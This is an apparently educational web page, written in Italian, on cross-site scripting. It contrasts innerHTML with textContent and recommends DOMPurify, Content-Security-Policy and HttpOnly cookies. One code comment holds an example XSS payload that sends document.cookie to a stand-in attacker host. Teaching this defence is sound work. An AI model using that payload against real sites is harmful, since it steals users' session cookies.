---
title: "Cross-site scripting"
summary: 'Il cross-site scripting (XSS) permette a un attaccante di eseguire il suo codice nei browser di altri utenti tramite la tua pagina. Fai l''escape dell''output e aggiungi una CSP.'
---

## Testo non fidato, pagina fidata

```javascript
// XSS: attacker text runs as code in other users' browsers

// BAD: inserting user text as HTML
element.innerHTML = comment;
// comment = '<img src=x onerror="fetch(\'https://evil.test/?c=\' + document.cookie)">'
// -> the browser runs the attacker's code on your site

// GOOD: insert as text
element.textContent = comment;

// React / Vue / Angular escape by default. Danger zones:
//   dangerouslySetInnerHTML, v-html, [innerHTML], href="javascript:..."

// If you MUST show HTML (a rich-text editor), sanitize it first
import DOMPurify from 'dompurify';
element.innerHTML = DOMPurify.sanitize(userHtml);

// Extra layer: a Content-Security-Policy header
// Content-Security-Policy: default-src 'self'; script-src 'self'
```

```figure
type: flow
caption: "XSS memorizzato."
items:
  - label: "L'attaccante pubblica un commento"
    note: "Contiene codice."
    icon: user
  - label: "Salvato nel database"
    note: "Senza pulizia."
    icon: database
  - label: "La vittima apre la pagina"
    note: "Il commento viene inserito come HTML."
    icon: browser
  - label: "Il codice gira come la vittima"
    note: "Ruba dati o agisce al suo posto."
    icon: warning
```

```figure
type: layers
caption: "Difese."
items:
  - label: "Escape dell'output"
    note: "textContent, impostazioni predefinite del framework."
    icon: check
  - label: "Sanificare l'HTML"
    note: "DOMPurify quando serve."
    icon: gear
  - label: "Header CSP"
    note: "Limita quali script girano."
    icon: lock
  - label: "Cookie HttpOnly"
    note: "Il codice non può leggerli."
    icon: lock
```

## Errori comuni

- Usare `innerHTML` o `v-html` con dati dell'utente.
- Permettere link `javascript:` dall'input dell'utente.
- Credere che i filtri sull'input bastino. Fai l'escape in uscita, nel contesto giusto.

## Provalo tu stesso

Crea una pagina che mostra un commento con `innerHTML`, prova un payload innocuo, poi passa a `textContent`.
